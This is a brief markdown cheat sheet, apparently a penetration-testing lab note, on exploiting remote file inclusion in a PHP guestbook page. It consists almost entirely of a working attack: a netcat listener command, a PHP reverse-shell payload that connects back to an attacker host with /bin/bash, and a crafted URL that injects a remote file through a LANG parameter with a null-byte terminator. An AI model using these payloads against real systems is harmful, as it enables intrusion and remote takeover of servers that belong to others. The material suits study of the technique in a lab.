## Goals
* Execute evil code from remote file

## In attacker PC
* Listen at port 4444: nc -nlvp 4444
* To create evil code to contain to-be-executed-code. It should be a reverse shell code, btw: `<?php echo shell_exec("nc -nv attacker-ip 4444 -e /bin/bash");?>`
* To execute remote code `http://victim_ip/addguestbook.php?name=a&comment=b&LANG=http://attacker_ip/evil.txt%00`